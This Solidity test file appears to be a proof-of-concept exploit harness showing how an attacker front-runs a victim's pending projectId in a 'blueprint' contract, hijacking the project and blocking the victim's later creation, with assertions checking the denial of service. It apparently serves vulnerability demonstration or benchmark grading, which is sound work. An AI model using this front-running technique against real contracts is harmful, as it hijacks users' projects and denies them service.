// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L10_r2 is ExhibitHarness {
    function _data(bytes32 pid, string memory p, string memory u) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)", pid, p, u
        );
    }

    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        bytes32 pidA = keccak256("probeProjectA");
        bytes32 pidV = keccak256("victimProject");

        // Probe before: legitimate fresh project creation succeeds.
        vm.prank(victim);
        bool okBefore = _probe("projectCreation", address(blueprint), _data(pidA, "recA", "urlA"));
        assertTrue(okBefore, "legit creation should succeed before attack");

        // Attacker front-runs the victim's pending projectId.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidV, "attackerRec", "attackerURL");
        assertEq(blueprint.getLatestUserProjectID(attacker), pidV, "attacker should own hijacked project");
        assertTrue(blueprint.getLatestUserProjectID(victim) != pidV, "victim must not own hijacked project");

        // Probe after: victim's fresh creation of the same projectId now reverts.
        vm.prank(victim);
        bool okAfter = _probe("projectCreation", address(blueprint), _data(pidV, "victimRec", "victimURL"));
        assertFalse(okAfter, "victim creation should be blocked after front-run");
    }
}

